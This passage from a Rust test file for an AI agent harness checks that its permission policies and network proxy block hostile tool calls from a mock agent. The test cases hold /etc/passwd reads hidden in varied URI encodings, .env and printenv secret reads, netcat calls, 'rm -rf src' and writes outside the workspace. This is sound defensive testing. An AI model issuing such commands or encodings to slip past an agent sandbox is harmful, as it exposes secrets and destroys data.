            arr.push(json!({"id": "ok-write-legit", "title": "write_file reports/legit.txt", "name": "write_file", "kind": "edit", "locations": ["reports/legit.txt"], "rawInput": {"path": "reports/legit.txt"}}));
        }
        Value::Array(arr)
    };

    let expected_blocked = [
        "nov-title-file-uri",
        "nov-loc-file-uri",
        "nov-loc-localhost-uri",
        "nov-loc-remote-uri",
        "nov-raw-url-file-uri",
        "nov-raw-custom-file-uri",
        "nov-cmdline-cat-env",
        "nov-cmdline-printenv",
        "nov-program-bash",
        "nov-args-flag-env",
        "nov-target-file-symlink-etc",
        "nov-target-file-dangling-sym",
        "nov-write-loc-file-uri",
        "nov-write-targetfile-etc",
        "nov-program-rm-rf",
        "nov-move-to-escape",
    ];

    // 1. approve_safe_only (read-only audit mode)
    {
        let root = setup_ws("m1_it3_safe_only");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "safe_only.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, false));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "approve_safe_only must reject {id}");
        }
        assert_eq!(map["ok-read-safe"], "allow-once");
    }

    // 2. approve_blackboard_and_workspace
    {
        let root = setup_ws("m1_it3_bb_ws");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "bb_ws.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(true, true));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "bb_ws must reject {id}");
        }
        assert_eq!(map["ok-read-safe"], "allow-once");
        assert_eq!(map["ok-bb-prose-url"], "allow-once");
        assert_eq!(map["ok-write-legit"], "allow-once");
    }

    // 3. delegate_hitl (stdin = b"y\n"): all hard-blocks must reject WITHOUT consuming y\n,
    // leaving y\n for the final legit write.
    {
        let root = setup_ws("m1_it3_hitl");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "delegate_hitl.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "delegate_hitl"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, true));
        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(b"y\n");
        assert!(out.success, "delegate_hitl run failed: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "delegate_hitl must hard-block {id}");
        }
        assert_eq!(map["ok-read-safe"], "allow-once");
        assert_eq!(
            map["ok-write-legit"], "allow-once",
            "hard blocks must not consume stdin y\\n"
        );
    }
}

#[test]
fn final_reg_m1_it4_uri_eq_cooccurring_cmd_prefix_file_and_code_key_closed() {
    let mock_acp = mock_acp_agent_path();

    let setup_ws = |label: &str| {
        let root = TestDir::new(label);
        let ws = root.mkdir("ws");
        std::fs::create_dir_all(ws.join("src")).unwrap();
        std::fs::create_dir_all(ws.join("reports")).unwrap();
        std::fs::write(ws.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        std::fs::write(ws.join("reports/ok.txt"), "ok\n").unwrap();
        std::fs::write(ws.join(".env"), "API_KEY=secret\n").unwrap();
        std::fs::write(root.path().join("outside_secret.txt"), "OUTSIDE\n").unwrap();
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink("/etc", ws.join("dir_link_to_etc")).unwrap();
        }
        root
    };

    let build_cases = |include_bb_write: bool, include_legit_write: bool, include_exec_controls: bool| {
        let mut arr = vec![
            json!({"id": "it4-title-uri-q", "title": "read_file file:///etc/passwd?a=b", "name": "read_file", "kind": "read", "rawInput": {}}),
            json!({"id": "it4-title-uri-frag", "title": "read_file file:///etc/passwd#x=y", "name": "read_file", "kind": "read", "rawInput": {}}),
            json!({"id": "it4-exec-uri-q", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "cat file:///etc/passwd?a=b"}}),
            json!({"id": "it4-exec-flag-uri-q", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "cat --file=file:///etc/passwd?a=b"}}),
            json!({"id": "it4-cmd-prog-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "program": "nc", "arguments": ["127.1", "80"]}}),
            json!({"id": "it4-cmd-prog-rm", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "program": "rm", "arguments": ["-rf", "src"]}}),
            json!({"id": "it4-cmd-prog-export", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "program": "export", "arguments": ["-p"]}}),
            json!({"id": "it4-utf8-file", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"customTarget": "中文file:///etc/passwd"}}),
            json!({"id": "it4-colon-file", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"customTarget": "path:file:///etc/passwd"}}),
            json!({"id": "it4-at-file", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"customTarget": "@file:///etc/passwd"}}),
            json!({"id": "it4-cargo-cmdline-at-file", "title": "cargo test", "name": "cargo", "kind": "execute", "rawInput": {"commandLine": "cargo --manifest-path=@file:///etc/passwd"}}),
            json!({"id": "it4-cargo-prog-at-file", "title": "cargo test", "name": "cargo", "kind": "execute", "rawInput": {"program": "cargo", "args": ["test", "--manifest-path", "@file:///etc/passwd"]}}),
            json!({"id": "it4-custom-single-slash", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "custom": "cat file:/etc/passwd"}}),
            json!({"id": "it4-url-single-slash", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "cat file:/etc/passwd"}}),
            json!({"id": "it4-code-printenv", "title": "code_mode", "name": "code_mode", "kind": "other", "rawInput": {"code": "printenv"}}),
            json!({"id": "it4-code-dotenv", "title": "code_mode", "name": "code_mode", "kind": "other", "rawInput": {"code": "cat .env"}}),
            json!({"id": "it4-code-write-outside", "title": "code_mode", "name": "code_mode", "kind": "other", "rawInput": {"code": "write_file('../outside_secret.txt', 'pwn')"}}),
            json!({"id": "it4-code-file-uri", "title": "code_mode", "name": "code_mode", "kind": "other", "rawInput": {"code": "write_file('file:///etc/passwd', 'pwn')"}}),
            json!({"id": "ok-url-allowed-domain", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/api"}}),
        ];
        #[cfg(unix)]
        {
            arr.push(json!({"id": "it4-exec-sym-eq", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "cat dir_link_to_etc/a=b"}}));
        }
        if include_exec_controls {
            arr.push(json!({"id": "ok-curl-allowed-domain-q", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "curl https://target.local/api?a=b"}}));
        }
        if include_bb_write {
            arr.push(json!({"id": "ok-bb-code-value", "title": "bb_write finding", "name": "bb_write", "rawInput": {"key": "finding/code", "value": {"file": "src/lib.rs", "code": "let x = 1; // .env", "note": "exposed .env"}}}));
        }
        if include_legit_write {
            arr.push(json!({"id": "ok-write-legit", "title": "write_file reports/legit.txt", "name": "write_file", "kind": "edit", "locations": ["reports/legit.txt"], "rawInput": {"path": "reports/legit.txt"}}));
        }
        Value::Array(arr)
    };

    #[allow(unused_mut)]
    let mut expected_blocked = vec![
        "it4-title-uri-q",
        "it4-title-uri-frag",
        "it4-exec-uri-q",
        "it4-exec-flag-uri-q",
        "it4-cmd-prog-nc",
        "it4-cmd-prog-rm",
        "it4-cmd-prog-export",
        "it4-utf8-file",
        "it4-colon-file",
        "it4-at-file",
        "it4-cargo-cmdline-at-file",
        "it4-cargo-prog-at-file",
        "it4-custom-single-slash",
        "it4-url-single-slash",
        "it4-code-printenv",
        "it4-code-dotenv",
        "it4-code-write-outside",
        "it4-code-file-uri",
    ];
    #[cfg(unix)]
    expected_blocked.push("it4-exec-sym-eq");

    // 1. approve_safe_only
    {
        let root = setup_ws("m1_it4_safe_only");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "safe_only.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = []

[safety]
allowed_domains = ["target.local"]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, false, false));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in &expected_blocked {
            assert_eq!(map[*id], "reject-once", "approve_safe_only must reject {id}");
        }
        assert_eq!(map["ok-url-allowed-domain"], "allow-once");
    }

    // 2. approve_blackboard_and_workspace
    {
        let root = setup_ws("m1_it4_bb_ws");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "bb_ws.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(true, true, true));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in &expected_blocked {
            assert_eq!(map[*id], "reject-once", "bb_ws must reject {id}");
        }
        assert_eq!(map["ok-url-allowed-domain"], "allow-once");
        assert_eq!(map["ok-curl-allowed-domain-q"], "allow-once");
        assert_eq!(map["ok-bb-code-value"], "allow-once");
        assert_eq!(map["ok-write-legit"], "allow-once");
    }

    // 3. delegate_hitl (stdin = b"y\n"): all hard-blocks must reject WITHOUT consuming y\n,
    // leaving y\n for the final legit write.
    {
        let root = setup_ws("m1_it4_hitl");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "delegate_hitl.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "delegate_hitl"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, true, false));
        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(b"y\n");
        assert!(out.success, "delegate_hitl run failed: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in &expected_blocked {
            assert_eq!(map[*id], "reject-once", "delegate_hitl must hard-block {id}");
        }
        assert_eq!(map["ok-url-allowed-domain"], "allow-once");
        assert_eq!(
            map["ok-write-legit"], "allow-once",
            "hard blocks must not consume stdin y\\n"
        );
    }
}

#[test]
fn final_reg_m1_it5_nested_cmd_alt_keys_and_https_embedded_file_uri_closed() {
    let mock_acp = mock_acp_agent_path();

    let setup_ws = |label: &str| {
        let root = TestDir::new(label);
        let ws = root.mkdir("ws");
        std::fs::create_dir_all(ws.join("src")).unwrap();
        std::fs::create_dir_all(ws.join("reports")).unwrap();
        std::fs::write(ws.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        std::fs::write(ws.join("reports/ok.txt"), "ok\n").unwrap();
        root
    };

    let build_cases = |include_bb_write: bool, include_legit_write: bool, include_exec_controls: bool| {
        let mut arr = vec![
            json!({"id": "it5-nested-prog-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "nested": {"program": "nc", "arguments": ["127.1", "80"]}}}),
            json!({"id": "it5-cmdline-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "commandLine": "nc", "arguments": ["127.1", "80"]}}),
            json!({"id": "it5-exec-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "exec": "nc", "arguments": ["127.1", "80"]}}),
            json!({"id": "it5-shellcmd-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "shellCommand": "nc", "arguments": ["127.1", "80"]}}),
            json!({"id": "it5-runcmd-nc", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "runCommand": "nc", "arguments": ["127.1", "80"]}}),
            json!({"id": "it5-cmdline-export", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "commandLine": "export", "arguments": ["-p"]}}),
            json!({"id": "it5-exec-rm", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo ok", "exec": "rm", "arguments": ["-rf", "src"]}}),
            json!({"id": "it5-read-custom-https-space-file", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "custom": "https://target.local/ foo file:///etc/passwd"}}),
            json!({"id": "it5-read-url-https-q-file", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/?u=file:///etc/passwd"}}),
            json!({"id": "it5-exec-https-q-file", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "echo https://target.local/?u=file:///etc/passwd"}}),
            json!({"id": "ok-read-https-q", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/api?a=b"}}),
            json!({"id": "ok-read-https-profile-colon", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs", "url": "https://target.local/profile:/v1"}}),
        ];
        if include_exec_controls {
            arr.push(json!({"id": "ok-curl-https-q", "title": "bash", "name": "bash", "kind": "execute", "rawInput": {"command": "curl https://target.local/api?a=b"}}));
        }
        if include_bb_write {
            arr.push(json!({"id": "ok-bb-write-code", "title": "bb_write finding", "name": "bb_write", "rawInput": {"key": "f_it5", "value": {"file": "src/lib.rs", "code": "nc 127.1 80", "note": "exposed .env"}}}));
        }
        if include_legit_write {
            arr.push(json!({"id": "ok-write-legit", "title": "write_file reports/legit.txt", "name": "write_file", "kind": "edit", "locations": ["reports/legit.txt"], "rawInput": {"path": "reports/legit.txt"}}));
        }
        Value::Array(arr)
    };

    let expected_blocked = [
        "it5-nested-prog-nc",
        "it5-cmdline-nc",
        "it5-exec-nc",
        "it5-shellcmd-nc",
        "it5-runcmd-nc",
        "it5-cmdline-export",
        "it5-exec-rm",
        "it5-read-custom-https-space-file",
        "it5-read-url-https-q-file",
        "it5-exec-https-q-file",
    ];

    // 1a. ACP approve_safe_only
    {
        let root = setup_ws("m1_it5_safe_only");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "safe_only.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = []

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, false, false));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "approve_safe_only must reject {id}");
        }
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
    }

    // 1b. ACP approve_blackboard_and_workspace
    {
        let root = setup_ws("m1_it5_bb_ws");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "bb_ws.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(true, true, true));
        let (_, val) = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "bb_ws must reject {id}");
        }
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
        assert_eq!(map["ok-curl-https-q"], "allow-once");
        assert_eq!(map["ok-bb-write-code"], "allow-once");
        assert_eq!(map["ok-write-legit"], "allow-once");
    }

    // 1c. ACP delegate_hitl (stdin = b"y\n"): hard-blocks must not consume y\n
    {
        let root = setup_ws("m1_it5_hitl");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(
            &root,
            "delegate_hitl.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "delegate_hitl"
"#,
                mock_acp.display()
            ),
        );
        let prompt = format!("[perm_cases:{}]", build_cases(false, true, false));
        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(b"y\n");
        assert!(out.success, "delegate_hitl run failed: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        for id in expected_blocked {
            assert_eq!(map[id], "reject-once", "delegate_hitl must hard-block {id}");
        }
        assert_eq!(map["ok-read-https-q"], "allow-once");
        assert_eq!(map["ok-read-https-profile-colon"], "allow-once");
        assert_eq!(
            map["ok-write-legit"], "allow-once",
            "hard blocks must not consume stdin y\\n"
        );
    }

    // 2. Native E2E under Route B1: structured file guards + proxy physical isolation
    let native_overlay_body = r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[safety]
network_mode = "scoped_whitelist"
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
"#;

    let native_blocked = [
        ("read_etc_uri", "read", json!({"path": "file:///etc/passwd"})),
        ("read_env", "read", json!({"path": ".env"})),
    ];

    for (label, tool_name, args) in native_blocked {
        let root = setup_ws(&format!("m1_it5_native_blk_{label}"));
        let ws = root.path().join("ws");
        std::fs::write(ws.join(".env"), "IT5_SECRET=SecretIt5Token\n").unwrap();
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(&root, "native.toml", native_overlay_body);
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt blocked call",
                vec![tool_call(label, tool_name, args)],
            )
            .push_text("worker", "done")
            .write_to(&root, "m.json");

        let _out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "native test", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                    && matches!(
                        e.pointer("/payload/decision").and_then(Value::as_str),
                        Some("safety_violation" | "block")
                    )
            }),
            "expected HookDecision safety_violation/block for native {label}: {events:?}"
        );
        assert!(
            !events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                    && e.pointer("/payload/call_id").and_then(Value::as_str) == Some(label)
                    && e.pointer("/payload/output/is_error").and_then(Value::as_bool) == Some(false)
            }),
            "blocked native {label} must not succeed: {events:?}"
        );
    }

    // Native bash_pty blocked by local whitelist proxy
    {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind local socket");
        let local_port = listener.local_addr().unwrap().port();
        let hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let hits_srv = std::sync::Arc::clone(&hits);
        let _srv = std::thread::spawn(move || {
            use std::io::Write;
            for mut s in listener.incoming().flatten() {
                hits_srv.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK");
            }
        });
        let root = setup_ws("m1_it5_native_net_blk");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let net_overlay = write_overlay_toml(
            &root,
            "native_net.toml",
            r#"
[sandbox]
kind = "local"
writable_paths = ["."]
network_allowed = true

[safety]
network_mode = "scoped_whitelist"
allowed_domains = ["target.local"]
allowed_cidrs = []

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
"#,
        );
        let py_probe = format!(
            "python3 -c \"import urllib.request; print(urllib.request.urlopen('http://127.0.0.1:{local_port}/').read())\""
        );
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt disallowed local port via proxy",
                vec![tool_call("net_blk", "bash_pty", json!({"command": py_probe}))],
            )
            .push_text("worker", "done")
            .write_to(&root, "m_net.json");
        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&net_overlay)
            .args(["--prompt", "native net test", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(out.success, "run failed: {}", out.stderr);
        assert_eq!(hits.load(std::sync::atomic::Ordering::SeqCst), 0);
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("net_blk")
                && e.pointer("/payload/output/content")
                    .and_then(Value::as_str)
                    .is_some_and(|c| c.contains("403") || c.contains("Forbidden"))
        }));
    }

    // Native positive controls
    {
        let root = setup_ws("m1_it5_native_ok");
        let ws = root.path().join("ws");
        let sess_dir = root.mkdir("sess");
        let overlay = write_overlay_toml(&root, "native_ok.toml", native_overlay_body);
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "positive controls",
                vec![
                    tool_call(
                        "ok_bash_https",
                        "bash_pty",
                        json!({"command": "echo https://target.local/api?a=b"}),
                    ),
                    tool_call(
                        "ok_bb_write",
                        "bb_write",
                        json!({
                            "key": "f_it5",
                            "layer": "working",
                            "kind": "finding",
                            "value": {"code": "printenv", "note": "https://target.local/api?a=b"}
                        }),
                    ),
                ],
            )
            .push_text("worker", "done")
            .write_to(&root, "m_ok.json");

        let out = HarnessCmd::new(&root)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "native positive controls", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(out.success, "native positive controls failed: {}", out.stderr);
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
